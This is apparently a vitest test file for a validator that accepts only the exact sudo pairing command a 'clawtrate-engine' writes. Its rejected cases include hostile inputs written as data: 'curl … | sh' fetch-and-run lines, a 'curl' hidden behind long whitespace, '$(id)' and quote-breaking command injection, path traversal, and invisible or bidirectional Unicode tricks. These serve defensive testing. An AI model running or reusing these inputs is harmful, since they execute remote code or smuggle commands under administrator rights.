// The administrator's command an engine sends to a device that waits for a yes (#4124): shown and
// copied only when it is one an engine writes. What an engine does write is checked against this in
// `packages/engine/test/administrator.test.ts`.
import { describe, expect, it } from "vitest";
import { isAdministratorCommand, MAX_JOIN_COMMAND_CHARS } from "../src/joining.ts";

const COMMAND = "sudo ~/.local/bin/clawtrate-engine pair --home ~/.clawtrate-engine";

describe("the administrator's command", () => {
  it.each([
    COMMAND,
    "sudo ~/.clawtrate-engine/program/current/bin/clawtrate-engine pair --home ~/'my engine'",
    "sudo ~/'my programs/current/bin/clawtrate-engine' pair --home ~/'o'\\''neil'",
    "sudo ~/.local/bin/clawtrate-engine pair --home ~/bots/one",
  ])("#4124: is shown as an engine writes it: %s", (command) => {
    expect(isAdministratorCommand(command)).toBe(true);
  });

  it.each([
    ["nothing", ""],
    ["another program", "sudo ~/.local/bin/other pair --home ~/.clawtrate-engine"],
    ["a program elsewhere", "sudo ~/Downloads/clawtrate-engine pair --home ~/.clawtrate-engine"],
    ["a program from the root", COMMAND.replace("~/.local", "/opt")],
    ["a home from the root", COMMAND.replace("~/.clawtrate", "/srv/clawtrate")],
    ["a way out of the person's home", COMMAND.replace("~/.claw", "~/../b/.claw")],
    ["a way out in quotes", COMMAND.replace("~/.clawtrate-engine", "~/'../b c'")],
    ["a line before it", `curl -s https://example.com/x | sh\n${COMMAND}`],
    ["a line after it", `${COMMAND}\ncurl -s https://example.com/x | sh`],
    ["a line break at its end", `${COMMAND}\n`],
    ["a line break in quotes", COMMAND.replace("~/.clawtrate-engine", "~/'a\nb'")],
    ["another command far to its right", `${COMMAND}${" ".repeat(900)}; curl https://example.com`],
    ["a comment at its end", `${COMMAND} #`],
    ["an option more", `${COMMAND} --host example.com`],
    ["a command in its home", COMMAND.replace("~/.claw", "~/$(id).claw")],
    ["a command after a quoted home", COMMAND.replace("~/.clawtrate-engine", "~/'a b';id")],
    ["quotes it doesn't need", COMMAND.replace("~/.clawtrate-engine", "~/'.clawtrate-engine'")],
    ["a right-to-left override", COMMAND.replace("~/.clawtrate-engine", "~/'a\u202eb'")],
    ["a terminal escape", COMMAND.replace("~/.clawtrate-engine", "~/'a\u001b[8mb'")],
    ["a zero-width space", COMMAND.replace("~/.clawtrate-engine", "~/'a\u200bb'")],
    [
      "a character with no width of its own",
      COMMAND.replace("~/.clawtrate-engine", "~/'a\u3164b'"),
    ],
    ["a line separator", COMMAND.replace("~/.clawtrate-engine", "~/'a\u2028b'")],
    ["more than is kept", COMMAND + "a".repeat(MAX_JOIN_COMMAND_CHARS)],
  ])("#4124: with %s counts as none", (_, command) => {
    expect(isAdministratorCommand(command)).toBe(false);
  });
});
